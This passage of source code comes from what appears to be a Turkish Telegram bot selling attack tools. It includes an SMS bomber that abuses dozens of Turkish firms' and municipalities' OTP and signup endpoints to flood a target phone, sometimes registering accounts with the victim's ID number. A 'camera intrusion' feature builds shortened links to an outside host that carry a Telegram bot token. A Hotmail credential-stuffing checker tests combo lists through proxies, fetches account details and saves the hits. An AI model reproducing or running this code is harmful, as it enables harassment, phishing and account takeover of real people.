            headers = {"User-Agent":"Mozilla/5.0","Accept":"*/*","Referer":"https://www.money.com.tr/money-kartiniz-var-mi","Content-Type":"application/x-www-form-urlencoded; charset=UTF-8","X-Requested-With":"XMLHttpRequest","Origin":"https://www.money.com.tr"}
            data = {"phone": f"{self.phone[:3]} {self.phone[3:10]}", "GRecaptchaResponse": ""}
            r = self.session.post(url, headers=headers, data=data, timeout=self.req_timeout)
            if r.json().get("resultType") == 0:
                self._ok("Money")
            else:
                self._fail("Money")
        except Exception:
            self._fail("Money")

    def Alixavien(self):
        try:
            url = "https://www.alixavien.com.tr:443/api/member/sendOtp"
            headers = {"User-Agent":"Mozilla/5.0","Accept":"*/*","Referer":"https://www.alixavien.com.tr/","Content-Type":"application/json","Origin":"https://www.alixavien.com.tr"}
            r = self.session.post(url, headers=headers, json={"Phone":self.phone,"XID":""}, timeout=self.req_timeout)
            if r.json().get("isError") is False:
                self._ok("Alixavien")
            else:
                self._fail("Alixavien")
        except Exception:
            self._fail("Alixavien")

    def Jimmykey(self):
        try:
            r = self.session.post(f"https://www.jimmykey.com:443/tr/p/User/SendConfirmationSms?gsm={self.phone}&gRecaptchaResponse=undefined", timeout=self.req_timeout)
            if r.json().get("Sonuc") is True:
                self._ok("Jimmykey")
            else:
                self._fail("Jimmykey")
        except Exception:
            self._fail("Jimmykey")

    def Ido(self):
        try:
            r = self.session.post("https://api.ido.com.tr:443/idows/v2/register",
                json={"birthDate":True,"captcha":"","checkPwd":"313131","code":"","day":24,"email":self.mail,"emailNewsletter":False,"firstName":"MEMATI","gender":"MALE","lastName":"BAS","mobileNumber":"0"+self.phone,"month":9,"pwd":"313131","smsNewsletter":True,"tckn":self.tc,"termsOfUse":True,"year":1977}, timeout=self.req_timeout)
            if r.status_code == 200: self.adet += 1
        except: pass
    def Fatih(self):
        try:
            r = self.session.post("https://ebelediye.fatih.bel.tr:443/Sicil/KisiUyelikKaydet",
                data={"SahisUyelik.TCKimlikNo":self.tc,"SahisUyelik.DogumTarihi":"28.12.1999","SahisUyelik.Ad":"Memati","SahisUyelik.Soyad":"Bas","SahisUyelik.CepTelefonu":self.phone,"SahisUyelik.EPosta":self.mail,"SahisUyelik.Sifre":"Memati31","SahisUyelik.SifreyiDogrula":"Memati31","recaptchaValid":"true"}, verify=False, timeout=self.req_timeout)
            if r.status_code == 200: self.adet += 1
        except: pass
    def Sancaktepe(self):
        try:
            r = self.session.post("https://e-belediye.sancaktepe.bel.tr:443/Sicil/KisiUyelikKaydet",
                data={"SahisUyelik.TCKimlikNo":self.tc,"SahisUyelik.DogumTarihi":"13.01.2000","SahisUyelik.Ad":"MEMATİ","SahisUyelik.Soyad":"BAS","SahisUyelik.CepTelefonu":self.phone,"SahisUyelik.EPosta":self.mail,"SahisUyelik.Sifre":"Memati31","SahisUyelik.SifreyiDogrula":"Memati31","recaptchaValid":"true"}, verify=False, timeout=self.req_timeout)
            if r.status_code == 200: self.adet += 1
        except: pass
    def Bayrampasa(self):
        try:
            r = self.session.post("https://ebelediye.bayrampasa.bel.tr:443/Sicil/KisiUyelikKaydet",
                data={"SahisUyelik.TCKimlikNo":self.tc,"SahisUyelik.DogumTarihi":"07.06.2000","SahisUyelik.Ad":"MEMATİ","SahisUyelik.Soyad":"BAS","SahisUyelik.CepTelefonu":self.phone,"SahisUyelik.EPosta":self.mail,"SahisUyelik.Sifre":"Memati31","SahisUyelik.SifreyiDogrula":"Memati31","recaptchaValid":"true"}, verify=False, timeout=self.req_timeout)
            if r.status_code == 200: self.adet += 1
        except: pass

# Sadece yeni SMS servisleri (eskiler çağrılmaz)
_SMS_ALLOWED = {
    "KahveDunyasi", "Wmf", "Bim", "Englishhome", "Suiste", "KimGb", "Evidea",
    "Ucdortbes", "TiklaGelsin", "Naosstars", "Koton", "Hayatsu", "Hizliecza",
    "Metro", "File", "Akasya", "Akbati", "Komagene", "Porty", "Tasdelen",
    "Uysal", "Yapp", "YilmazTicaret", "Beefull", "Dominos", "Baydoner", "Pidem",
    "Frink", "Bodrum", "KofteciYusuf", "Little", "Orwi", "Coffy", "Hamidiye",
    "Fatih", "Sancaktepe", "Bayrampasa", "Money", "Alixavien", "Jimmykey", "Ido",
}

def _get_sms_services():
    skip = {"adet", "fail", "last_ok", "last_fail", "_ok", "_fail"}
    return [
        a for a in dir(SendSms)
        if callable(getattr(SendSms, a))
        and not a.startswith("_")
        and a not in skip
        and a in _SMS_ALLOWED
    ]

def _sms_status_text(phone, mode, sms, services_n, limit=None):
    mode_txt = "🚀 Turbo" if mode == "turbo" else "⚡ Normal"
    return (
        f"💣 <b>SMS Bomber — Canlı</b>\n"
        f"━━━━━━━━━━━━━━━━━━━━━\n"
        f"📱 Hedef: <code>{phone}</code>\n"
        f"⚙️ Mod: <b>{mode_txt}</b> · 🔌 {services_n} servis\n"
        f"━━━━━━━━━━━━━━━━━━━━━\n"
        f"✅ Başarılı: <b>{sms.adet}</b>\n"
        f"❌ Başarısız: <b>{sms.fail}</b>\n"
        f"📊 Toplam deneme: <b>{sms.adet + sms.fail}</b>\n"
        f"━━━━━━━━━━━━━━━━━━━━━\n"
        f"🟢 Son OK: <code>{sms.last_ok or '—'}</code>\n"
        f"🔴 Son Fail: <code>{sms.last_fail or '—'}</code>\n"
        f"━━━━━━━━━━━━━━━━━━━━━\n"
        f"🛑 /smsstop · 📊 /smsstatus"
    )

def _sms_worker(phone, mail, mode, limit, interval, stop_event, uid, bot_instance, status_mid=None, chat_id=None):
    sms = SendSms(phone, mail)
    services = _get_sms_services()
    last_edit = 0
    try:
        def _tick(force=False):
            nonlocal last_edit
            now = time.time()
            if not force and now - last_edit < 2.5:
                return
            last_edit = now
            with _SMS_LOCK:
                if uid in _SMS_SESSIONS:
                    _SMS_SESSIONS[uid]["count"] = sms.adet
                    _SMS_SESSIONS[uid]["fail"] = sms.fail
                    _SMS_SESSIONS[uid]["last_ok"] = sms.last_ok
                    _SMS_SESSIONS[uid]["last_fail"] = sms.last_fail
            if status_mid and chat_id:
                try:
                    bot_instance.edit_message_text(
                        _sms_status_text(phone, mode, sms, len(services), limit),
                        chat_id, status_mid, parse_mode="HTML",
                    )
                except Exception:
                    pass

        if mode == "turbo":
            while not stop_event.is_set():
                threads = []
                for fn in services:
                    if stop_event.is_set():
                        break
                    def _run(name=fn):
                        prev = sms.adet
                        try:
                            getattr(sms, name)()
                            if sms.adet == prev:
                                sms._fail(name)
                            else:
                                sms.last_ok = name
                        except Exception:
                            sms._fail(name)
                    th = threading.Thread(target=_run, daemon=True)
                    threads.append(th)
                    th.start()
                for th in threads:
                    try:
                        th.join(timeout=6)
                    except Exception:
                        pass
                _tick()
                if limit and sms.adet >= limit:
                    stop_event.set()
                    break
        else:
            while not stop_event.is_set():
                for fn in services:
                    if stop_event.is_set():
                        break
                    if limit and sms.adet >= limit:
                        stop_event.set()
                        break
                    prev = sms.adet
                    try:
                        getattr(sms, fn)()
                        if sms.adet == prev:
                            sms._fail(fn)
                        else:
                            sms.last_ok = fn
                    except Exception:
                        sms._fail(fn)
                    _tick()
                if interval > 0:
                    stop_event.wait(interval)
        _tick(force=True)
    except Exception as e:
        print(f"[SMS WORKER] {e}")
    finally:
        with _SMS_LOCK:
            if uid in _SMS_SESSIONS:
                _SMS_SESSIONS[uid]["running"] = False
                _SMS_SESSIONS[uid]["count"] = sms.adet
                _SMS_SESSIONS[uid]["fail"] = sms.fail
        if status_mid and chat_id:
            try:
                bot_instance.edit_message_text(
                    f"🏁 <b>SMS Bomber Bitti</b>\n"
                    f"━━━━━━━━━━━━━━━━━━━━━\n"
                    f"📱 Hedef: <code>{phone}</code>\n"
                    f"✅ Başarılı: <b>{sms.adet}</b>\n"
                    f"❌ Başarısız: <b>{sms.fail}</b>\n"
                    f"📊 Toplam: <b>{sms.adet + sms.fail}</b>\n"
                    f"━━━━━━━━━━━━━━━━━━━━━",
                    chat_id, status_mid, parse_mode="HTML",
                )
            except Exception:
                pass


def _launch_sms_bomb(uid, phone, mail, mode, limit, interval, bot_instance):
    with _SMS_LOCK:
        if uid in _SMS_SESSIONS and _SMS_SESSIONS[uid].get("running"):
            bot_instance.send_message(uid, "⚠️ Zaten aktif SMS bombardımanı var!\n/smsstop ile durdurun.")
            return
    stop_event = threading.Event()
    services = _get_sms_services()
    mode_txt = "🚀 Turbo" if mode == "turbo" else "⚡ Normal"
    status_txt = (
        "💣 <b>SMS Bomber — Canlı</b>\n"
        "━━━━━━━━━━━━━━━━━━━━━\n"
        f"📱 Hedef: <code>{phone}</code>\n"
        f"⚙️ Mod: <b>{mode_txt}</b> · 🔌 {len(services)} servis\n"
        "━━━━━━━━━━━━━━━━━━━━━\n"
        "✅ Başarılı: <b>0</b>\n"
        "❌ Başarısız: <b>0</b>\n"
        "📊 Toplam deneme: <b>0</b>\n"
        "━━━━━━━━━━━━━━━━━━━━━\n"
        "🟢 Son OK: <code>—</code>\n"
        "🔴 Son Fail: <code>—</code>\n"
        "━━━━━━━━━━━━━━━━━━━━━\n"
        "🟢 Durum: <b>Aktif</b>\n"
        "🛑 /smsstop · 📊 /smsstatus"
    )
    status_msg = bot_instance.send_message(uid, status_txt, parse_mode="HTML")
    t = threading.Thread(
        target=_sms_worker,
        args=(phone, mail, mode, limit, interval, stop_event, uid, bot_instance, status_msg.message_id, uid),
        daemon=True,
    )
    with _SMS_LOCK:
        _SMS_SESSIONS[uid] = {
            "running": True, "thread": t, "event": stop_event,
            "count": 0, "fail": 0, "last_ok": "", "last_fail": "",
            "target": phone, "mode": mode,
            "start_time": datetime.now().strftime("%H:%M:%S"),
            "services": len(services), "status_mid": status_msg.message_id,
        }
    t.start()

# Kamera iptal sonrası kısa süre tekrar token sormasın
_CAMERA_CANCEL_TS = {}

def _clear_camera_state(bot_instance, uid, chat_id=None, mark_cancel=False):
    """Kamera token state + next_step temizle."""
    try:
        st = USER_STATES.get(uid) or {}
        if not st or st.get("action") == "camera_token":
            USER_STATES.pop(uid, None)
    except Exception:
        try:
            USER_STATES.pop(uid, None)
        except Exception:
            pass
    try:
        cid = chat_id or uid
        bot_instance.clear_step_handler_by_chat_id(cid)
    except Exception:
        pass
    if mark_cancel:
        _CAMERA_CANCEL_TS[uid] = time.time()


def _process_camera_token(msg, bot_instance):
    """Kamera link: token al, doğrula, query.gamer.gd ile kısa link üret. Kanal yok."""
    uid = msg.from_user.id
    chat_id = msg.chat.id
    text = (msg.text or "").strip()
    low = text.lower().replace("ı", "i").replace("İ", "i")

    # iptal kelimeleri
    if low in ("iptal", "cancel", "/cancel", "/iptal", "cik", "çık", "vazgec", "vazgeç", "geri"):
        _clear_camera_state(bot_instance, uid, chat_id, mark_cancel=True)
        bot_instance.reply_to(msg, "❌ Kamera Sızma iptal edildi.")
        return

    if not is_premium_camera(uid):
        _clear_camera_state(bot_instance, uid, chat_id, mark_cancel=True)
        bot_instance.reply_to(msg, "🔒 Bu servis için üyelik gerekli. Araçlar menüsünden satın al.")
        return

    token = text
    if not token or ":" not in token or len(token) < 30:
        mk = InlineKeyboardMarkup(row_width=1)
        mk.add(_btn("Iptal", "camera_cancel", "danger", icon="back"))
        bot_instance.reply_to(
            msg,
            "❌ Geçersiz token formatı.\nTekrar gönder veya <b>İptal</b> butonuna bas.",
            reply_markup=mk,
            parse_mode="HTML",
        )
        return

    url = f"https://api.telegram.org/bot{token}/getMe"
    try:
        r = requests.get(url, timeout=10).json()
    except Exception:
        mk = InlineKeyboardMarkup(row_width=1)
        mk.add(_btn("Iptal", "camera_cancel", "danger", icon="back"))
        bot_instance.reply_to(msg, "❌ Telegram API erişim hatası. Tekrar dene.", reply_markup=mk)
        return

    if not r.get("ok"):
        mk = InlineKeyboardMarkup(row_width=1)
        mk.add(_btn("Iptal", "camera_cancel", "danger", icon="back"))
        bot_instance.reply_to(msg, "❌ Geçersiz token. Tekrar dene veya İptal'e bas.", reply_markup=mk)
        return

    _clear_camera_state(bot_instance, uid, chat_id)
    bot_instance.reply_to(msg, "✅ *Token doğrulandı!*", parse_mode="Markdown")

    long_url = f"http://query.gamer.gd/C1.html?id={chat_id}&token={token}"
    try:
        short = requests.get(
            "https://clck.ru/--",
            params={"url": long_url},
            timeout=10
        ).text.strip()
    except Exception:
        bot_instance.reply_to(msg, "❌ Link kısaltma hatası.")
        return

    bot_instance.send_message(
        chat_id,
        f"🔗 *Kısaltılmış Bağlantınız:*\n{short}",
        parse_mode="Markdown"
    )

def _sms_step1_number(msg, bot_instance):
    uid = msg.from_user.id
    phone = msg.text.strip()
    if not (phone.isdigit() and len(phone) == 10):
        bot_instance.reply_to(msg, "❌ Geçersiz numara! 10 haneli olmalı (başında 0 olmadan).\nÖrnek: 5306524123"); return
    m = bot_instance.reply_to(msg, f"📱 Hedef: <code>{phone}</code>\n📧 Mail adresi girin (bilmiyorsanız - gönderin):")
    register_step(bot_instance, m, lambda m: _sms_step2_mail(m, phone, bot_instance))

def _sms_step2_mail(msg, phone, bot_instance):
    mail = msg.text.strip()
    if mail == "-": mail = ""
    if mail and ("@" not in mail or "." not in mail): mail = ""
    mk = InlineKeyboardMarkup(row_width=2)
    mk.add(_btn("Normal Mod", f"sms_normal_{phone}_{mail}", "primary", icon="sms"),
           _btn("Turbo Mod", f"sms_turbo_{phone}_{mail}", "success", icon="fire"))
    bot_instance.reply_to(msg, f"📱 Hedef: <code>{phone}</code>\n📧 Mail: <code>{mail or 'Rastgele'}</code>\n⚙️ <b>Mod seçin:</b>", reply_markup=mk)

def _sms_normal_settings(msg, phone, mail, bot_instance):
    uid = msg.from_user.id
    try:
        parts = msg.text.strip().split()
        limit = int(parts[0]) if parts else 0
        interval = float(parts[1]) if len(parts) > 1 else 0
    except: limit = 0; interval = 0
    if limit < 0: limit = 0
    if interval < 0: interval = 0
    _launch_sms_bomb(uid, phone, mail, "normal", limit, interval, bot_instance)

# ══════════════════════════════════════════════════════════════
#  HOTMAIL CHECKER
# ══════════════════════════════════════════════════════════════
HOTMAIL_QUEUE = queue.Queue()
HOTMAIL_CURRENT_TASK = None
HOTMAIL_QUEUE_LOCK = threading.Lock()
HOTMAIL_QUEUE_RUNNING = False
HOTMAIL_QUEUE_THREAD = None
HOTMAIL_THREADS = 10
HOTMAIL_HIT = 0; HOTMAIL_BAD = 0; HOTMAIL_ERROR = 0; HOTMAIL_2FA = 0
HOTMAIL_REWARDS = 0; HOTMAIL_PROCESSED = 0
HOTMAIL_LOCK = threading.Lock()
HOTMAIL_KEYWORD_HITS = {}; HOTMAIL_COUNTRY_HITS = {}; HOTMAIL_START_TIME = None
PROXY_LIST = []; PROXY_INDEX = 0; PROXY_LOCK = threading.Lock()

COUNTRY_CODES = {"TR":"🇹🇷","US":"🇺🇸","GB":"🇬🇧","DE":"🇩🇪","FR":"🇫🇷","BR":"🇧🇷","AR":"🇦🇷",
                 "MX":"🇲🇽","TH":"🇹🇭","ES":"🇪🇸","IT":"🇮🇹","NL":"🇳🇱","RU":"🇷🇺","CN":"🇨🇳",
                 "JP":"🇯🇵","KR":"🇰🇷","IN":"🇮🇳","AU":"🇦🇺","CA":"🇨🇦","ZA":"🇿🇦"}

def get_country_flag(code): return COUNTRY_CODES.get(code.upper(), f"🌍 {code.upper()}")

def get_next_proxy():
    global PROXY_INDEX
    with PROXY_LOCK:
        if not PROXY_LIST: return None
        p = PROXY_LIST[PROXY_INDEX % len(PROXY_LIST)]
        PROXY_INDEX += 1
        return p

def _get_login_session(proxy=None):
    session = requests.Session()
    session.headers.update({
        "User-Agent":"Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36",
        "Accept":"text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8",
        "Accept-Language":"en-US,en;q=0.9","Accept-Encoding":"gzip, deflate, br",
        "DNT":"1","Connection":"keep-alive","Upgrade-Insecure-Requests":"1",
        "Sec-Fetch-Dest":"document","Sec-Fetch-Mode":"navigate","Sec-Fetch-Site":"none",
        "Sec-Fetch-User":"?1","Cache-Control":"max-age=0",
    })
    if proxy: session.proxies = {"http":proxy,"https":proxy}
    return session

def _extract_login_params(session, email):
    try:
        url = "https://login.live.com/oauth20_authorize.srf"
        params = {"client_id":"e9b154d0-7658-433b-bb25-6b8e0a8a7c59",
                  "redirect_uri":"https://login.live.com/oauth20_desktop.srf",
                  "response_type":"code","scope":"openid profile email",
                  "login_hint":email,"mkt":"en-US"}
        resp = session.get(url, params=params, timeout=15, allow_redirects=True)
        text = resp.text
        ppft_match = re.search(r'name="PPFT"[^>]*value="([^"]+)"', text)
        ppft = ppft_match.group(1) if ppft_match else None
        url_post_match = re.search(r'urlPost:[\'"]?([^\'",}]+)', text)
        url_post = url_post_match.group(1) if url_post_match else "https://login.live.com/ppsecure/post.srf"
        flow_token_match = re.search(r'"sFT":"([^"]+)"', text)
        flow_token = flow_token_match.group(1) if flow_token_match else ppft
        sctx_match = re.search(r'"sCtx":"([^"]+)"', text)
        sctx = sctx_match.group(1) if sctx_match else ""
        cookies = session.cookies.get_dict()
        return {"success":True,"ppft":flow_token or ppft,"url_post":url_post,"sctx":sctx,
                "cookies":cookies,"text_sample":text[:500]}
    except Exception as e:
        return {"success": False, "error": str(e)}

def _check_hotmail_simple(email, password, proxy=None):
    """Basit login.live.com post (berofc imzaları) — OAuth başarısız olursa yedek."""
    try:
        session = requests.Session()
        session.headers.update({
            "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36",
            "Accept": "*/*",
            "Host": "login.live.com",
            "Pragma": "no-cache",
        })
        if proxy:
            session.proxies = {"http": proxy, "https": proxy}
        # Canlı PPFT al
        auth = session.get(
            "https://login.live.com/oauth20_authorize.srf",
            params={
                "client_id": "0000000040170455",
                "response_type": "token",
                "scope": "service::ssl.live.com::MBI_SSL",
                "redirect_uri": "https://login.live.com/oauth20_desktop.srf",
                "login_hint": email,
            },
            timeout=15,
        )
        ppft_m = re.search(r'name="PPFT"[^>]*value="([^"]+)"', auth.text)
        ppft = ppft_m.group(1) if ppft_m else ""
        url_post_m = re.search(r'urlPost["\']?\s*[:=]\s*["\']([^"\']+)', auth.text)
        url_post = url_post_m.group(1) if url_post_m else "https://login.live.com/ppsecure/post.srf"
        data = {
            "i13": "0", "login": email, "loginfmt": email, "type": "11",
            "LoginOptions": "3", "passwd": password, "ps": "2",
            "PPFT": ppft, "PPSX": "Pa", "NewUser": "1", "fspost": "0",
            "CookieDisclosure": "0", "IsFidoSupported": "0",
            "isSignupPost": "0", "isRecoveryAttemptPost": "0", "i19": "12498",
        }
        resp = session.post(url_post, data=data, timeout=15, allow_redirects=True)
        text = resp.text or ""
        loc = resp.url or ""
        # HIT imzaları
        if any(x in loc for x in ("access_token", "code=", "oauth20_desktop")) or \
           any(x in text for x in ("access_token", "ANON", "WLSSC")):
            return {"status": "hit", "email": email, "password": password,
                    "name": "Bilinmiyor", "country": "Bilinmiyor", "detail": "Login OK (simple)"}
        # 2FA / Factor
        if 'name="ipt" id="ipt"' in text or any(x in text.lower() for x in (
            "two-step", "2fa", "authenticator", "security code", "proofup", "mfa",
            "verify your identity", "additional security", "enter code", "send code"
        )):
            return {"status": "2fa", "email": email, "password": password, "detail": "2FA / Factor"}
        # BAD
        if "Type = {SQSA: 6, CSS: 5," in text or any(x in text.lower() for x in (
            "incorrect password", "wrong password", "doesn't exist", "invalid password",
            "that password is incorrect", "we couldn't find", "account not found",
            "doesn't look right", "password is incorrect"
        )):
            return {"status": "bad", "email": email, "password": password, "detail": "Invalid credentials"}
        if "sSigninName" in text:
            return {"status": "bad", "email": email, "password": password, "detail": "Still on login form"}
        return {"status": "error", "email": email, "password": password, "detail": "Unknown (simple)"}
    except Exception as e:
        return {"status": "error", "detail": str(e)}


def _check_hotmail_oauth(email, password, proxy=None, max_retries=3):
    for attempt in range(max_retries):
        session = _get_login_session(proxy)
        try:
            params = _extract_login_params(session, email)
            if not params["success"]:
                # OAuth param alınamadı → basit yöntem dene
                simple = _check_hotmail_simple(email, password, proxy)
                if simple.get("status") in ("hit", "2fa", "bad"):
                    return simple
                if attempt < max_retries - 1:
                    time.sleep(1)
                    continue
                return {"status": "error", "detail": params.get("error", "Param extraction failed")}
            ppft = params["ppft"]
            url_post = params["url_post"]
            cookies = params["cookies"]
            login_data = {
                "login": email, "loginfmt": email, "type": "11", "LoginOptions": "3",
                "passwd": password, "KMSI": "1", "NewUser": "1", "PPFT": ppft, "PPSX": "Pa",
                "i13": "0", "ps": "2", "fspost": "0", "CookieDisclosure": "0",
                "IsFidoSupported": "1", "isSignupPost": "0", "isRecoveryAttemptPost": "0", "i19": "0",
            }
            cookie_str = "; ".join([f"{k}={v}" for k, v in cookies.items()])
            headers = {
                "Content-Type": "application/x-www-form-urlencoded",
                "Origin": "https://login.live.com",
                "Referer": "https://login.live.com/",
                "Cookie": cookie_str,
            }
            resp = session.post(url_post, data=login_data, headers=headers, timeout=20, allow_redirects=False)
            text = resp.text or ""
            headers_resp = resp.headers
            status_code = resp.status_code
            location = headers_resp.get("Location", "") or ""

            # HIT — redirect / token
            if "code=" in location or "access_token" in location:
                token_info = _get_access_token_from_redirect(session, location)
                account_info = _get_account_info(token_info.get("token")) if token_info.get("token") else {}
                return {
                    "status": "hit", "email": email, "password": password,
                    "name": account_info.get("name", "Bilinmiyor"),
                    "country": account_info.get("country", "Bilinmiyor"),
                    "detail": "Login successful",
                }

            # 2FA — klasik + ipt alanı (berofc imzası)
            if 'name="ipt" id="ipt"' in text or "proofup" in location.lower() or any(
                x in text.lower() for x in (
                    "two-step", "2fa", "authenticator", "security code",
                    "verify your identity", "additional security", "microsoft authenticator",
                    "enter code", "send code", "proofup", "mfa", "two factor",
                )
            ):
                return {"status": "2fa", "email": email, "password": password, "detail": "2FA enabled"}

            # BAD — SQSA + metin imzaları
            if "Type = {SQSA: 6, CSS: 5," in text or any(
                x in text.lower() for x in (
                    "incorrect password", "wrong password", "doesn't exist",
                    "account doesn't exist", "invalid password", "sign in error",
                    "that password is incorrect", "we couldn't find", "account not found",
                    "doesn't look right", "password is incorrect", "login failed",
                )
            ):
                return {"status": "bad", "email": email, "password": password, "detail": "Invalid credentials"}

            # Hâlâ login formu
            if "sSigninName" in text and status_code == 200:
                return {"status": "bad", "email": email, "password": password, "detail": "Invalid credentials"}

            if any(x in text.lower() for x in (
                "captcha", "recaptcha", "challenge", "verify you're human",
                "i'm not a robot", "g-recaptcha",
            )):
                return {"status": "captcha", "email": email, "password": password, "detail": "Captcha required"}

            if any(x in text.lower() for x in (
                "locked", "suspended", "blocked", "temporarily locked",
                "unusual activity", "security alert", "account restricted",
            )):
                return {"status": "locked", "email": email, "password": password, "detail": "Account locked"}

            # Bilinmeyen → basit yöntem dene
            simple = _check_hotmail_simple(email, password, proxy)
            if simple.get("status") in ("hit", "2fa", "bad"):
                return simple
            return {
                "status": "error", "email": email, "password": password,
                "detail": f"Unknown response (status={status_code})", "sample": text[:200],
            }
        except requests.exceptions.ProxyError as e:
            if attempt < max_retries - 1:
                time.sleep(1)
                continue
            return {"status": "error", "detail": f"Proxy error: {str(e)}"}
        except requests.exceptions.Timeout:
            if attempt < max_retries - 1:
                time.sleep(2)
                continue
            return {"status": "error", "detail": "Timeout"}
        except Exception as e:
            if attempt < max_retries - 1:
                time.sleep(1)
                continue
            return {"status": "error", "detail": str(e)}
        finally:
            session.close()

def _get_access_token_from_redirect(session, location):
    try:
        if 'code=' in location:
            code = location.split('code=')[1].split('&')[0]
            token_url = "https://login.live.com/oauth20_token.srf"
            data = {"client_id":"e9b154d0-7658-433b-bb25-6b8e0a8a7c59","code":code,
                    "redirect_uri":"https://login.live.com/oauth20_desktop.srf",
                    "grant_type":"authorization_code"}
            resp = session.post(token_url, data=data, timeout=15)
            if resp.status_code == 200:
                jd = resp.json()
                return {"token":jd.get("access_token"),"refresh_token":jd.get("refresh_token"),"success":True}
            return {"success": False}
    except: return {"success": False}

def _get_account_info(access_token):
    if not access_token: return {}
    try:
        resp = requests.get("https://graph.microsoft.com/v1.0/me",
                            headers={"Authorization":f"Bearer {access_token}"}, timeout=10)
        if resp.status_code == 200:
            data = resp.json()
            return {"name":data.get("displayName","Bilinmiyor"),
                    "email":data.get("mail") or data.get("userPrincipalName",""),
                    "country":data.get("country","Bilinmiyor"),
                    "job":data.get("jobTitle",""),"phone":data.get("mobilePhone","")}
        return {}
    except: return {}

@dataclass
class HotmailTask:
    user_id: int
    user_name: str
    combo_list: list
    thread_count: int
    status_msg_id: int
    chat_id: int
    is_premium: bool = False
    task_id: str = None
    queue_position: int = 0
    keywords: list = None
    def __post_init__(self):
        if not self.task_id: self.task_id = f"{self.user_id}_{datetime.now().strftime('%Y%m%d%H%M%S')}"
        if not self.keywords: self.keywords = get_user_keywords(self.user_id)

def hotmail_worker(combo_line, user_id, user_name, is_premium, keywords):
    global HOTMAIL_HIT, HOTMAIL_BAD, HOTMAIL_ERROR, HOTMAIL_2FA, HOTMAIL_REWARDS, HOTMAIL_PROCESSED
    global HOTMAIL_KEYWORD_HITS, HOTMAIL_COUNTRY_HITS
    try:
        if ":" not in combo_line:
            with HOTMAIL_LOCK: HOTMAIL_BAD += 1; HOTMAIL_PROCESSED += 1
            return
        email, password = combo_line.split(":", 1)
        email = email.strip(); password = password.strip()
        if not email or not password:
            with HOTMAIL_LOCK: HOTMAIL_BAD += 1; HOTMAIL_PROCESSED += 1
            return
        time.sleep(0.1)
        proxy = get_next_proxy()
        result = _check_hotmail_oauth(email, password, proxy=proxy, max_retries=3)
        status = result["status"]
        with HOTMAIL_LOCK:
            HOTMAIL_PROCESSED += 1
            if status == "hit":
                HOTMAIL_HIT += 1
                save_hotmail_log(user_id, user_name, email, password, "HIT", result.get("detail", ""))
                name = result.get("name", "Bilinmiyor")
                country = result.get("country", "Bilinmiyor")
                email_lower = email.lower()
                for kw in keywords:
                    if kw.lower() in email_lower:
                        HOTMAIL_KEYWORD_HITS[kw] = HOTMAIL_KEYWORD_HITS.get(kw, 0) + 1; break
                if '.' in email:
                    domain = email.split('.')[-1].upper()
                    if len(domain) == 2: HOTMAIL_COUNTRY_HITS[domain] = HOTMAIL_COUNTRY_HITS.get(domain, 0) + 1
                if "rewards" in email_lower or "microsoft" in email_lower: HOTMAIL_REWARDS += 1
                hit_line = f"{email}:{password}"
                if name != "Bilinmiyor": hit_line += f" | Name: {name}"
                if country != "Bilinmiyor": hit_line += f" | Country: {country}"
                with open(f"hits_{user_id}.txt", "a", encoding="utf-8") as f: f.write(hit_line + "\n")
                print(f"✅ HIT | {user_name} | {email}:{password}")
            elif status == "2fa":
                HOTMAIL_2FA += 1
                save_hotmail_log(user_id, user_name, email, password, "2FA", result.get("detail", ""))
            elif status == "captcha":
                HOTMAIL_ERROR += 1
                save_hotmail_log(user_id, user_name, email, password, "CAPTCHA", result.get("detail", ""))
            elif status == "locked":
                HOTMAIL_ERROR += 1
                save_hotmail_log(user_id, user_name, email, password, "LOCKED", result.get("detail", ""))
            elif status == "bad":
                HOTMAIL_BAD += 1
                save_hotmail_log(user_id, user_name, email, password, "BAD", result.get("detail", ""))
            else:
                HOTMAIL_ERROR += 1
                save_hotmail_log(user_id, user_name, email, password, "ERROR", result.get("detail", "Unknown"))
    except Exception as e:
        with HOTMAIL_LOCK: HOTMAIL_ERROR += 1; HOTMAIL_PROCESSED += 1
        print(f"⚠️ WORKER ERROR | {user_name} | {e}")

def hotmail_check(username, password):
    proxy = get_next_proxy()
    return _check_hotmail_oauth(username, password, proxy=proxy, max_retries=3)["status"]

def process_hotmail_queue():
    global HOTMAIL_CURRENT_TASK, HOTMAIL_QUEUE_RUNNING, main_bot
    global HOTMAIL_HIT, HOTMAIL_BAD, HOTMAIL_ERROR, HOTMAIL_2FA, HOTMAIL_REWARDS
    global HOTMAIL_KEYWORD_HITS, HOTMAIL_COUNTRY_HITS, HOTMAIL_START_TIME
    while HOTMAIL_QUEUE_RUNNING:
        try:
            try: task = HOTMAIL_QUEUE.get(timeout=5)
            except queue.Empty: continue
            HOTMAIL_START_TIME = time.time()
            HOTMAIL_HIT = 0; HOTMAIL_BAD = 0; HOTMAIL_ERROR = 0; HOTMAIL_2FA = 0
            HOTMAIL_KEYWORD_HITS = {}; HOTMAIL_COUNTRY_HITS = {}
            with HOTMAIL_QUEUE_LOCK:
                HOTMAIL_CURRENT_TASK = {"user_id":task.user_id,"user_name":task.user_name,
                                        "combo_list":task.combo_list,"is_premium":task.is_premium,
                                        "chat_id":task.chat_id,"status_msg_id":task.status_msg_id,
                                        "keywords":task.keywords}
            print(f"\n🚀 HOTMAIL BAŞLADI | {task.user_name} | {len(task.combo_list)} satır")
            try:
                if main_bot:
                    main_bot.edit_message_text(
                        f"🚀 **Hotmail Checker Başladı!**\n👤 {task.user_name}\n"
                        f"📂 Toplam: {len(task.combo_list)} satır\n⚙️ Thread: {task.thread_count}\n"
                        f"{'⭐ Premium' if task.is_premium else '🆓 Free'}\n"
                        f"📌 İlerleme: 0/{len(task.combo_list)}",
                        task.chat_id, task.status_msg_id)
            except: pass
            try:
                with ThreadPoolExecutor(max_workers=task.thread_count) as executor:
                    futures = []
                    for line in task.combo_list:
                        futures.append(executor.submit(hotmail_worker, line, task.user_id, task.user_name, task.is_premium, task.keywords))
                    processed = 0; total = len(task.combo_list)
                    for future in as_completed(futures):
                        processed += 1
                        try: future.result()
                        except: pass
                        if processed % 10 == 0 or processed == total:
                            try:
                                if main_bot:
                                    elapsed = int(time.time() - HOTMAIL_START_TIME)
                                    cpm = int(processed / (elapsed / 60)) if elapsed > 0 else 0
                                    main_bot.edit_message_text(
